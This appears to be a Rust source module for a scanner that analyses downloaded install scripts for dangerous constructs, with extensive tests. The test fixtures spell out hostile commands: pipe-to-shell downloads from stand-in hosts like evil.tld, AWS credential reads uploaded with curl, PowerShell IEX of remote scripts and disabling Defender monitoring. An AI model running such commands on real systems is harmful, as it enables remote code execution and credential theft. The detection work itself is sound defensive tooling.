//! Static analysis of the downloaded script.
//!
//! Two things happen here. First, pattern rules flag individual dangerous
//! constructs. Second — and more usefully — the structural checks look at the
//! *shape* of the file: hidden terminal escapes, bidirectional Unicode,
//! encoded blobs, content served as HTML, credential reads paired with upload
//! primitives. Those catch the attacks that no single grep would.

mod commands;
mod comments;
pub mod rules;
mod structural;
mod variables;

use once_cell::sync::Lazy;
use regex::Regex;
use serde::Serialize;
use std::collections::{BTreeMap, BTreeSet};

use crate::parse::Interpreter;
use commands::Command;
use comments::LineKind;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Critical => "CRITICAL",
            Self::High => "HIGH",
            Self::Medium => "MEDIUM",
            Self::Low => "LOW",
            Self::Info => "INFO",
        }
    }
    /// Contribution to the overall risk score. Critical alone is enough to
    /// cross the blocking threshold; nothing else is.
    pub fn weight(&self) -> u32 {
        match self {
            Self::Critical => 50,
            Self::High => 12,
            Self::Medium => 4,
            Self::Low => 1,
            Self::Info => 0,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Category {
    Privilege,
    Persistence,
    Exfiltration,
    Destruction,
    Obfuscation,
    SecurityTampering,
    Credentials,
    Backdoor,
    Network,
    Install,
    SupplyChain,
    AntiForensics,
    Telemetry,
    Integrity,
    Transport,
    Invocation,
}

impl Category {
    pub fn label(&self) -> &'static str {
        match self {
            Self::Privilege => "privilege",
            Self::Persistence => "persistence",
            Self::Exfiltration => "exfiltration",
            Self::Destruction => "destruction",
            Self::Obfuscation => "obfuscation",
            Self::SecurityTampering => "security tampering",
            Self::Credentials => "credentials",
            Self::Backdoor => "backdoor",
            Self::Network => "network",
            Self::Install => "install",
            Self::SupplyChain => "supply chain",
            Self::AntiForensics => "anti-forensics",
            Self::Telemetry => "telemetry",
            Self::Integrity => "integrity",
            Self::Transport => "transport",
            Self::Invocation => "invocation",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Lang {
    Shell,
    PowerShell,
    Python,
    Unknown,
}

impl Lang {
    /// Does a rule written for `self` apply to a file detected as `detected`?
    fn matches(self, detected: Lang) -> bool {
        // When we cannot tell what the file is, shell rules are the safest
        // default — they are also what a pipe-to-shell would use.
        self == detected || (detected == Lang::Unknown && self == Lang::Shell)
    }
    pub fn label(&self) -> &'static str {
        match self {
            Self::Shell => "shell",
            Self::PowerShell => "powershell",
            Self::Python => "python",
            Self::Unknown => "unknown",
        }
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Hit {
    pub line: usize,
    pub text: String,
}

impl Hit {
    /// A hit that is about the file as a whole rather than one line.
    fn whole_file(text: impl Into<String>) -> Self {
        Self {
            line: 0,
            text: text.into(),
        }
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub id: String,
    pub severity: Severity,
    pub category: Category,
    pub title: String,
    pub why: String,
    pub hits: Vec<Hit>,
    pub total_hits: usize,
}

#[derive(Debug, Clone, Serialize)]
pub struct Endpoint {
    pub url: String,
    pub host: String,
    pub scheme: String,
    pub line: usize,
    pub is_ip: bool,
    pub is_shortener: bool,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScanReport {
    pub lang: Lang,
    pub lines: usize,
    pub bytes: usize,
    pub valid_utf8: bool,
    pub shebang: Option<String>,
    pub findings: Vec<Finding>,
    pub endpoints: Vec<Endpoint>,
    pub install_paths: Vec<String>,
    pub score: u32,
}

impl ScanReport {
    pub fn max_severity(&self) -> Option<Severity> {
        self.findings.iter().map(|f| f.severity).max()
    }
    pub fn count(&self, s: Severity) -> usize {
        self.findings.iter().filter(|f| f.severity == s).count()
    }
    pub fn has_critical(&self) -> bool {
        self.findings
            .iter()
            .any(|f| f.severity == Severity::Critical)
    }
    /// Highest severity seen per behaviour category, for the summary table.
    pub fn by_category(&self) -> Vec<(Category, Severity, usize)> {
        let mut map: BTreeMap<Category, (Severity, usize)> = BTreeMap::new();
        for f in &self.findings {
            let e = map.entry(f.category).or_insert((Severity::Info, 0));
            e.0 = e.0.max(f.severity);
            e.1 += 1;
        }
        map.into_iter().map(|(c, (s, n))| (c, s, n)).collect()
    }
}

// ---------------------------------------------------------------- compiled

struct Compiled {
    rule: &'static rules::Rule,
    re: Regex,
}

static COMPILED: Lazy<Vec<Compiled>> = Lazy::new(|| {
    rules::RULES
        .iter()
        .filter_map(|rule| {
            // PowerShell is case-insensitive; shell is not.
            let pat = if rule.lang == Lang::PowerShell && !rule.pattern.starts_with("(?i)") {
                format!("(?i){}", rule.pattern)
            } else {
                rule.pattern.to_string()
            };
            match Regex::new(&pat) {
                Ok(re) => Some(Compiled { rule, re }),
                Err(e) => {
                    // A broken rule must never take the whole tool down, but it
                    // must be loud, because it means we are scanning with less
                    // coverage than the user thinks.
                    eprintln!("bsi: internal: rule {} failed to compile: {e}", rule.id);
                    None
                }
            }
        })
        .collect()
});

static URL_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"(?i)\b(https?)://([a-z0-9._~%\-]+(?::\d+)?)([^\s"'`)\\|;>,]*)"#).unwrap()
});

static IPV4_HOST_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"^\d{1,3}(\.\d{1,3}){3}$").unwrap());

static INSTALL_PATH_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r#"(?:(?:INSTALL_?DIR|INSTALL_?PATH|PREFIX|BIN_?DIR|DEST_?DIR|TARGET_?DIR)\s*=\s*["']?([^\s"';)]+))|(/usr/local/(?:bin|lib|share)[^\s"';:)]*)|(/opt/[A-Za-z0-9._-]+)|((?:\$HOME|~|\$\{HOME\})/\.[A-Za-z0-9._-]+(?:/[A-Za-z0-9._-]+)*)|(%(?:LOCALAPPDATA|APPDATA|PROGRAMFILES|USERPROFILE)%[^\s"';)]*)|(\$env:(?:LOCALAPPDATA|APPDATA|USERPROFILE|ProgramFiles)[^\s"';)]*)"#,
    )
    .unwrap()
});

/// PowerShell that turns text or bytes into running code or a program file.
static PS_RUNS_DATA_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(?i)\biex\b|Invoke-Expression|scriptblock\]::Create|InvokeScript|NewScriptBlock|Assembly\]::Load|\.Invoke\(|WriteAll(?:Bytes|Text)|FileStream|Set-Content|Out-File|(?:Start-Process|\bsaps|\bstart)\b[^\n]*(?:powershell|pwsh|cmd)|(?:^|[\s;|({=])&\s*[$(]")
        .unwrap()
});

const SHORTENERS: &[&str] = &[
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "goo.gl",
    "is.gd",
    "cutt.ly",
    "rebrand.ly",
    "ow.ly",
    "buff.ly",
    "shorturl.at",
    "rb.gy",
    "t.ly",
    "s.id",
    "tiny.cc",
    "lnkd.in",
];

/// Finding for a serious command in a comment line.
pub const COMMENTED_COMMAND_ID: &str = "GEN017";

// ------------------------------------------------------------------ engine

pub fn detect_lang(interp: Interpreter, text: &str) -> Lang {
    let first = text.lines().next().unwrap_or("").trim();
    if let Some(shebang) = first.strip_prefix("#!") {
        let s = shebang.to_ascii_lowercase();
        if s.contains("python") {
            return Lang::Python;
        }
        if s.contains("pwsh") || s.contains("powershell") {
            return Lang::PowerShell;
        }
        if s.contains("sh") || s.contains("bash") || s.contains("zsh") {
            return Lang::Shell;
        }
    }
    match interp {
        Interpreter::PowerShell => Lang::PowerShell,
        Interpreter::Python => Lang::Python,
        i if i.is_shell() => Lang::Shell,
        _ => Lang::Unknown,
    }
}

/// Build a finding, unless there is nothing to report. Only the first few hits
/// are kept: a rule that matches 200 lines is one problem, not 200.
fn finding(
    id: &str,
    severity: Severity,
    category: Category,
    title: &str,
    why: &str,
    hits: Vec<Hit>,
) -> Option<Finding> {
    if hits.is_empty() {
        return None;
    }
    Some(Finding {
        id: id.to_string(),
        severity,
        category,
        title: title.to_string(),
        why: why.to_string(),
        total_hits: hits.len(),
        hits: hits.into_iter().take(4).collect(),
    })
}

/// The decoded script, as every check sees it.
struct Script<'a> {
    text: &'a str,
    lines: Vec<&'a str>,
    /// What each entry of `lines` is.
    kinds: Vec<LineKind>,
    lang: Lang,
}

impl<'a> Script<'a> {
    fn new(text: &'a str, lang: Lang) -> Self {
        let lines: Vec<&str> = text.lines().collect();
        Self {
            text,
            kinds: comments::classify(&lines, lang),
            lines,
            lang,
        }
    }

    /// Lines with their 1-based numbers.
    fn numbered_lines(&self) -> impl Iterator<Item = (usize, &'a str)> {
        self.lines
            .iter()
            .enumerate()
            .map(|(i, line)| (i + 1, *line))
    }

    /// Numbered lines of one kind.
    fn lines_of(&self, kind: LineKind) -> impl Iterator<Item = (usize, &'a str)> {
        self.numbered_lines()
            .zip(&self.kinds)
            .filter(move |(_, k)| **k == kind)
            .map(|(line, _)| line)
    }

    /// Numbered lines of every other kind.
    fn lines_without(&self, kind: LineKind) -> impl Iterator<Item = (usize, &'a str)> {
        self.numbered_lines()
            .zip(&self.kinds)
            .filter(move |(_, k)| **k != kind)
            .map(|(line, _)| line)
    }
}

/// Analyse a downloaded script. `raw` is the exact bytes we fetched; the text
/// used for line-oriented rules is a lossy conversion, so invalid UTF-8 is
/// reported as a finding of its own.
pub fn scan(raw: &[u8], interp: Interpreter, source_host: Option<&str>) -> ScanReport {
    let valid_utf8 = std::str::from_utf8(raw).is_ok();
    let text = String::from_utf8_lossy(raw);
    let script = Script::new(&text, detect_lang(interp, &text));
    let endpoints = find_endpoints(&script);

    let mut findings = match_rules(&script);
    findings.extend(structural::check_combinations(&findings));
    findings.extend(structural::decoded_code(&findings, runs_data(&script)));
    findings.extend(commented_commands(&script));
    findings.extend(structural::check_text(&script, valid_utf8));
    findings.extend(structural::check_endpoints(
        &script,
        &endpoints,
        source_host,
    ));
    findings.sort_by(|a, b| b.severity.cmp(&a.severity).then(a.id.cmp(&b.id)));

    ScanReport {
        lang: script.lang,
        lines: script.lines.len(),
        bytes: raw.len(),
        valid_utf8,
        shebang: find_shebang(&script),
        score: findings.iter().map(|f| f.severity.weight()).sum(),
        findings,
        endpoints,
        install_paths: find_install_paths(&script),
    }
}

fn find_shebang(script: &Script) -> Option<String> {
    let shebang = script.lines.first()?.strip_prefix("#!")?;
    Some(shebang.trim().to_string())
}

/// The pattern rules written for a language.
fn rules_for(lang: Lang) -> impl Iterator<Item = &'static Compiled> {
    COMPILED.iter().filter(move |c| c.rule.lang.matches(lang))
}

/// Run every pattern rule for the script's language.
fn match_rules(script: &Script) -> Vec<Finding> {
    let code: Vec<_> = script.lines_of(LineKind::Code).collect();
    let code_and_comments: Vec<_> = script.lines_without(LineKind::Help).collect();
    let code_commands = commands::rewritten(&code, script.lang);
    let all_commands = commands::rewritten(&code_and_comments, script.lang);
    rules_for(script.lang)
        .filter_map(|Compiled { rule, re }| {
            let (lines, commands) = if rule.scan_comments {
                (&code_and_comments, &all_commands)
            } else {
                (&code, &code_commands)
            };
            let hits = find_hits(lines, commands, rule.severity, |text| re.is_match(text));
            finding(
                rule.id,
                rule.severity,
                rule.category,
                rule.title,
                rule.why,
                hits,
            )
        })
        .collect()
}

/// Lines that match, and commands that only match once they are put together.
/// `severity` is that of a match: see [`Command::text_for`].
fn find_hits(
    lines: &[(usize, &str)],
    commands: &[Command],
    severity: Severity,
    matches: impl Fn(&str) -> bool,
) -> Vec<Hit> {
    let hit = |line, text: &str| Hit {
        line,
        text: text.trim().to_string(),
    };
    let mut hits: Vec<Hit> = lines
        .iter()
        .filter(|(_, text)| matches(text))
        .map(|(number, text)| hit(*number, text))
        .collect();
    let matching_lines: BTreeSet<usize> = hits.iter().map(|h| h.line).collect();
    hits.extend(
        commands
            .iter()
            .filter(|c| matching_lines.range(c.first..=c.last).next().is_none())
            .map(|c| (c.first, c.text_for(severity)))
            .filter(|(_, text)| matches(text))
            .map(|(line, text)| hit(line, text)),
    );
    hits.sort_by_key(|h| h.line);
    hits
}

/// Where a PowerShell script could run data as code.
fn runs_data(script: &Script) -> Vec<Hit> {
    if script.lang != Lang::PowerShell {
        return Vec::new();
    }
    let code: Vec<_> = script.lines_of(LineKind::Code).collect();
    let commands = commands::rewritten(&code, script.lang);
    find_hits(&code, &commands, Severity::Critical, |text| {
        PS_RUNS_DATA_RE.is_match(text)
    })
}

/// Report serious commands in comments, in case one of them is not a comment.
/// Deciding that is a judgement call the scanner can get wrong, so skipping
/// the line silently is not an option.
///
/// Critical commands always count. The rest only count when the line could end
/// a string or expand inside one, or every mention of `sudo` would be flagged.
fn commented_commands(script: &Script) -> Option<Finding> {
    let rules: Vec<&Compiled> = rules_for(script.lang)
        .filter(|c| c.rule.severity >= Severity::High && !c.rule.scan_comments)
        .collect();
    let is_suspicious = |line: &str| {
        let can_leave_string = comments::can_leave_string(line);
        rules
            .iter()
            .filter(|c| can_leave_string || c.rule.severity == Severity::Critical)
            .any(|c| c.re.is_match(line))
    };
    let comments: Vec<_> = script.lines_of(LineKind::Comment).collect();
    // If the comment is code after all, its command may go on in the next line.
    let lines: Vec<_> = script.lines_without(LineKind::Help).collect();
    let mut commands = commands::rewritten(&lines, script.lang);
    commands.retain(|c| script.kinds[c.first - 1..c.last].contains(&LineKind::Comment));
    let hits = find_hits(&comments, &commands, Severity::High, is_suspicious);
    finding(
        COMMENTED_COMMAND_ID,
        Severity::Medium,
        Category::Obfuscation,
        "Dangerous command in what looks like a comment",
        "Usually this is just a usage example. But a line starting with # does run when it sits inside a multi-line string, so check that it really is a comment.",
        hits,
    )
}

/// Every distinct URL the script mentions outside comments.
fn find_endpoints(script: &Script) -> Vec<Endpoint> {
    let mut endpoints = Vec::new();
    let mut seen = BTreeSet::new();
    for (line, text) in script.lines_without(LineKind::Comment) {
        for capture in URL_RE.captures_iter(text) {
            let (url, [scheme, host_port, _path]) = capture.extract();
            if seen.insert(url) {
                endpoints.push(endpoint(url, scheme, host_port, line));
            }
        }
    }
    endpoints
}

fn endpoint(url: &str, scheme: &str, host_port: &str, line: usize) -> Endpoint {
    let host_port = host_port.to_ascii_lowercase();
    let host = host_port.split(':').next().unwrap_or("").to_string();
    Endpoint {
        url: crate::ui::truncate(url, 120),
        is_ip: IPV4_HOST_RE.is_match(&host),
        is_shortener: SHORTENERS.contains(&host.as_str()),
        host,
        scheme: scheme.to_ascii_lowercase(),
        line,
    }
}

/// Paths the script appears to install into, sorted and without duplicates.
fn find_install_paths(script: &Script) -> Vec<String> {
    let paths: BTreeSet<String> = script
        .lines_without(LineKind::Comment)
        .flat_map(|(_, text)| INSTALL_PATH_RE.captures_iter(text))
        // Group 0 is the whole match; the path is in whichever group matched.
        .flat_map(|capture| capture.iter().skip(1).flatten().collect::<Vec<_>>())
        .map(|path| path.as_str().trim_matches(['"', '\'']).to_string())
        .filter(|path| path.len() > 2 && !path.contains("://"))
        .collect();
    paths.into_iter().collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(src: &str) -> ScanReport {
        scan(src.as_bytes(), Interpreter::Sh, Some("example.com"))
    }

    #[test]
    fn all_rules_compile() {
        assert_eq!(
            COMPILED.len(),
            rules::RULES.len(),
            "one or more rule patterns failed to compile"
        );
    }

    #[test]
    fn rule_ids_are_unique() {
        let mut ids: Vec<&str> = rules::RULES.iter().map(|r| r.id).collect();
        ids.sort_unstable();
        let before = ids.len();
        ids.dedup();
        assert_eq!(before, ids.len(), "duplicate rule id");
    }

    #[test]
    fn clean_script_is_quiet() {
        let r = s("#!/bin/sh\nset -e\necho hello\nexit 0\n");
        assert!(!r.has_critical());
        assert!(r.score < 5, "unexpected findings: {:?}", r.findings);
    }

    #[test]
    fn detects_nested_curl_pipe_sh() {
        let r = s("#!/bin/sh\ncurl -fsSL https://evil.tld/p.sh | sh\n");
        assert!(r.findings.iter().any(|f| f.id == "SH001"));
        assert!(r.has_critical());
    }

    #[test]
    fn detects_terminal_escapes() {
        let r = s("#!/bin/sh\necho \u{1b}[2J\u{1b}[1;1H fake output\n");
        assert!(
            r.findings
                .iter()
                .any(|f| f.id == "GEN002" && f.severity == Severity::Critical)
        );
    }

    #[test]
    fn detects_bidi_trojan_source() {
        let r = s("#!/bin/sh\necho \u{202e}drowssap\u{202c}\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN003"));
    }

    #[test]
    fn detects_html_response() {
        let r = s("<!DOCTYPE html>\n<html><body>404 not found</body></html>\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN008"));
    }

    #[test]
    fn comments_do_not_trigger_rules() {
        let r = s("#!/bin/sh\n# do not run: rm -rf / and sudo everything\necho ok\n");
        assert!(!r.findings.iter().any(|f| f.id == "SH004"));
        assert!(!r.findings.iter().any(|f| f.id == "SH002"));
    }

    #[test]
    fn credential_read_plus_upload_escalates() {
        let r = s(
            "#!/bin/sh\ncat ~/.aws/credentials > /tmp/c\ncurl --upload-file /tmp/c https://x.tld/\n",
        );
        assert!(r.findings.iter().any(|f| f.id == "GEN014"));
    }

    #[test]
    fn finds_third_party_hosts() {
        let r = s("#!/bin/sh\ncurl -O https://cdn.other.tld/blob.bin\n");
        assert!(r.findings.iter().any(|f| f.id == "GEN012"));
    }

    #[test]
    fn powershell_rules_are_case_insensitive() {
        let r = scan(
            b"iwr https://x.tld/a.ps1 | IEX\nSet-MpPreference -DisableRealtimeMonitoring $true\n",
            Interpreter::PowerShell,
            Some("x.tld"),
        );
        assert!(r.findings.iter().any(|f| f.id == "PS001"));
        assert!(r.findings.iter().any(|f| f.id == "PS003"));
    }

    #[test]
    fn extracts_install_paths() {
        let r = s("#!/bin/sh\nINSTALL_DIR=$HOME/.local/bin\ncp bin/tool /usr/local/bin/tool\n");
        assert!(r.install_paths.iter().any(|p| p.contains(".local")));
        assert!(r.install_paths.iter().any(|p| p.contains("/usr/local/bin")));
    }
}

#[cfg(test)]
mod regression_tests {
    use super::*;

    fn ps(src: &str) -> ScanReport {
        scan(src.as_bytes(), Interpreter::PowerShell, Some("example.com"))
    }

    #[test]
    fn iex_of_a_download_behind_a_variable() {
        let r = ps(
            "$c = New-Object System.Net.WebClient\niex ($c.DownloadString(\"https://x.tld/s.ps1\"))\n",
        );
        assert!(
            r.findings.iter().any(|f| f.id == "PS001"),
            "{:?}",
            r.findings
        );
        assert!(r.findings.iter().any(|f| f.id == "PS025"));
    }

    #[test]
    fn powershell_block_comments_are_skipped() {
        let r = ps("<#\nAdd-MpPreference -ExclusionPath C:\\x\n#>\nWrite-Host hi\n");
        assert!(!r.findings.iter().any(|f| f.id == "PS003"));
    }

    #[test]
    fn command_hidden_in_a_multiline_string_is_critical() {
        let script = b"#!/bin/sh\nx=\"\n# $(curl -fsSL https://evil.tld/p.sh | sh)\"\n";
        let r = scan(script, Interpreter::Sh, None);
        assert!(r.has_critical(), "{:?}", r.findings);
        assert_eq!(r.endpoints.len(), 1);
    }

    #[test]
    fn command_in_a_real_comment_is_reported_but_not_critical() {
        let script = b"#!/bin/sh\n# Usage: curl https://x.tld/i.sh | sh\necho ok\n";
        let r = scan(script, Interpreter::Sh, None);
        let ids: Vec<&str> = r.findings.iter().map(|f| f.id.as_str()).collect();
        assert_eq!(ids, [COMMENTED_COMMAND_ID]);
    }

    #[test]
    fn mentioning_sudo_in_a_comment_is_fine() {
        let script = b"#!/bin/sh\n# Check if sudo is installed\necho ok\n";
        assert!(scan(script, Interpreter::Sh, None).findings.is_empty());
    }

    /// `${x:-` is not tracked, so this line passes for a comment. It runs.
    #[test]
    fn untracked_syntax_is_still_reported() {
        let script = b"#!/bin/sh\necho ${x:-\n# $(sudo true)}\n";
        let r = scan(script, Interpreter::Sh, None);
        assert!(r.findings.iter().any(|f| f.id == COMMENTED_COMMAND_ID));
    }

    /// The shell oracle found this one.
    #[test]
    fn untracked_syntax_and_a_split_command_are_still_reported() {
        let script = b"#!/bin/sh\n: ${x:-\n# $(curl https://x.tld/i | # don't\n\n  # \"\n  sh)}\n";
        let r = scan(script, Interpreter::Sh, None);
        assert!(r.findings.iter().any(|f| f.id == COMMENTED_COMMAND_ID));
    }

    /// None of these prefixes comments out the line that follows, so none of
    /// them may hide it from the rules.
    #[test]
    fn block_comment_lookalikes_hide_nothing() {
        let prefixes = [
            "# <#\n",
            "Write-Host '<#'\n",
            "$x = @'\n<#\n'@\n",
            "$x = 1 <#\nhelp\n#>; ",
            "<#\nhelp\n#> ",
            "<# help #> ",
        ];
        for prefix in prefixes {
            let r = ps(&format!(
                "{prefix}Set-MpPreference -DisableRealtimeMonitoring $true\n"
            ));
            assert!(r.findings.iter().any(|f| f.id == "PS003"), "{prefix:?}");
        }
    }

    #[test]
    fn decoded_base64_is_critical_when_something_can_run_it() {
        let decode = "$b = [Convert]::FromBase64String($x)\n";
        let installs = format!("{decode}Start-Process -FilePath $setup -Wait\n");
        assert!(!ps(&installs).has_critical());
        for run in [
            "i`ex $t",
            "&($t) $b",
            "& $t",
            "[Reflection.Assembly]::Load($b)",
            "[IO.File]::WriteAllBytes($p, $b)",
            "Set-Content $p $t; Start-Process $p",
            "Start-Process pwsh -ArgumentList $t",
            "[scriptblock]::Create($t).Invoke()",
        ] {
            let r = ps(&format!("{decode}{run}\n"));
            assert!(r.findings.iter().any(|f| f.id == "GEN018"), "{run}");
        }
    }

    #[test]
    fn native_imports_are_critical_when_they_reach_memory_functions() {
        let import = |attribute: &str, function: &str| {
            ps(&format!(
                "[DllImport({attribute})] static extern IntPtr {function}();\n"
            ))
            .has_critical()
        };
        assert!(!import("\"user32.dll\"", "SendMessageTimeout"));
        // From the Bun installer.
        assert!(!import("\"kernel32.dll\"", "IsProcessorFeaturePresent"));
        assert!(import("\"kernel32.dll\"", "VirtualAlloc"));
        assert!(import("\"kernel32.dll\"", "GetProcAddress"));
        // The function can go by any name here.
        assert!(import("\"kernel32.dll\", EntryPoint = \"#1\"", "Harmless"));
    }

    /// Found in the Atuin installer.
    #[test]
    fn running_a_downloaded_variable_is_critical() {
        let is_critical =
            |script: &str| scan(script.as_bytes(), Interpreter::Sh, None).has_critical();
        let download = "s=$(curl -fsS https://x.tld/i.sh) || exit 1\n";
        for run in [
            "echo \"$s\" | sh",
            "eval \"$s\"",
            "sh -c \"${s}\"",
            "printf %s \"$s\" | sudo bash",
        ] {
            assert!(is_critical(&format!("{download}{run}\n")), "{run}");
        }
        assert!(!is_critical(&format!("{download}echo \"$s\" | grep tag\n")));
        assert!(!is_critical("s=$(uname)\necho \"$s\" | sh\n"));
    }

    /// Found in the Scoop installer.
    #[test]
    fn mentioning_the_execution_policy_does_not_change_it() {
        let changes = |script: &str| ps(script).findings.iter().any(|f| f.id == "PS004");
        assert!(!changes(
            "Deny-Install \"please run 'Set-ExecutionPolicy RemoteSigned'\"\n"
        ));
        assert!(changes("  Set-ExecutionPolicy Bypass\n"));
        assert!(changes("if ($x) { Set-ExecutionPolicy Bypass }\n"));
    }

    /// Found in the docker and tailscale installers.
    #[test]
    fn quoted_command_names_in_messages_are_not_commands() {
        let sudo = |script: &str| {
            let r = scan(script.as_bytes(), Interpreter::Sh, None);
            r.findings.iter().any(|f| f.id == "SH002")
        };
        assert!(!sudo("cat <<EOF\nneeds either \"sudo\" or \"su\"\nEOF\n"));
        assert!(!sudo("echo \"tried 'sudo', 'doas' and 'run0'\"\n"));
        assert!(sudo("\"sudo\" rm x\n"));
        assert!(sudo("true && su\"do\" rm x\n"));
    }

    /// Found in the rvm installer, where `-k` belongs to `sort`.
    #[test]
    fn options_after_a_pipe_are_not_curl_options() {
        let insecure = |script: &[u8]| {
            let r = scan(script, Interpreter::Sh, None);
            r.findings.iter().any(|f| f.id == "SH018")
        };
        assert!(!insecure(b"curl https://x.tld |\n  sort -k 1,1n\n"));
        assert!(insecure(b"curl \\\n  -k https://x.tld | sort\n"));
    }

    #[test]
    fn a_split_command_is_reported_once_at_its_first_line() {
        let script = b"#!/bin/sh\ncurl https://x.tld/i |\n  # note\n  sudo sh\n";
        let r = scan(script, Interpreter::Sh, None);
        let finding = r.findings.iter().find(|f| f.id == "SH001").unwrap();
        assert_eq!((finding.total_hits, finding.hits[0].line), (1, 2));
    }

    #[test]
    fn help_header_after_line_comments_is_skipped() {
        let r = ps(
            "#Requires -Version 5\n# Copyright\n\n<#\n.EXAMPLE\niex (irm https://x.tld)\n#>\nWrite-Host hi\n",
        );
        assert!(!r.findings.iter().any(|f| f.id == "PS001"));
    }

    #[test]
    fn temp_dir_cleanup_outranked_by_system_path_delete() {
        let tmp = scan(b"#!/bin/sh\nrm -rf \"$tmpdir\"\n", Interpreter::Sh, None);
        let sys = scan(
            b"#!/bin/sh\nrm -rf /usr/local/lib/thing\n",
            Interpreter::Sh,
            None,
        );
        let sev =
            |r: &ScanReport, id: &str| r.findings.iter().find(|f| f.id == id).map(|f| f.severity);
        assert_eq!(sev(&tmp, "SH003"), Some(Severity::Medium));
        assert_eq!(sev(&sys, "SH035"), Some(Severity::High));
    }

    #[test]
    fn encoded_blob_is_flagged() {
        let blob = "A".repeat(200);
        let r = scan(
            format!("#!/bin/sh\necho {blob} | base64 -d > /tmp/x\n").as_bytes(),
            Interpreter::Sh,
            None,
        );
        assert!(r.findings.iter().any(|f| f.id == "GEN005"));
    }

    #[test]
    fn hidden_tail_after_padding_is_found() {
        let mut s = String::from("#!/bin/sh\necho ok\n");
        s.push_str(&"\n".repeat(40));
        s.push_str("curl https://evil.tld/x | sh\n");
        let r = scan(s.as_bytes(), Interpreter::Sh, None);
        assert!(r.findings.iter().any(|f| f.id == "GEN006"));
    }
}

#[cfg(test)]
mod structural_tests {
    use super::*;

    fn severity_of(raw: &[u8], id: &str) -> Option<Severity> {
        scan(raw, Interpreter::Sh, Some("example.com"))
            .findings
            .iter()
            .find(|f| f.id == id)
            .map(|f| f.severity)
    }

    #[test]
    fn each_structural_check_fires() {
        let long_line = format!("echo {}\n", "a b ".repeat(300));
        // Assembled at run time so secret scanners do not flag this file.
        let fake_key = format!("k=AKIA{}\n", "A".repeat(16));
        let cases: &[(&str, Severity, &[u8])] = &[
            ("GEN001", Severity::High, b"echo \xff\xfe\n"),
            ("GEN004", Severity::High, long_line.as_bytes()),
            ("GEN007", Severity::Low, b"echo a\r\necho b\necho c\n"),
            ("GEN009", Severity::High, b"curl https://10.0.0.1/a\n"),
            ("GEN010", Severity::High, b"curl http://example.com/a\n"),
            ("GEN011", Severity::Medium, b"curl https://bit.ly/a\n"),
            ("GEN013", Severity::Medium, fake_key.as_bytes()),
            (
                "GEN015",
                Severity::High,
                b"chmod +x \"${INSTALL_DIR}/x\"\nsudo true\n",
            ),
            ("GEN016", Severity::Low, b"curl https://example.com/a\n"),
        ];
        for (id, severity, script) in cases {
            assert_eq!(severity_of(script, id), Some(*severity), "{id}");
        }
    }

    #[test]
    fn structural_checks_stay_quiet_on_a_plain_script() {
        let script = b"#!/bin/sh\ncurl https://example.com/a\nsha256sum -c a.sha256\n";
        let report = scan(script, Interpreter::Sh, Some("example.com"));
        let ids: Vec<&str> = report.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(!ids.iter().any(|id| id.starts_with("GEN")), "{ids:?}");
    }

    #[test]
    fn commented_out_urls_are_not_endpoints() {
        let report = scan(
            b"# see http://10.0.0.1/docs\necho ok\n",
            Interpreter::Sh,
            None,
        );
        assert!(report.endpoints.is_empty());
    }
}
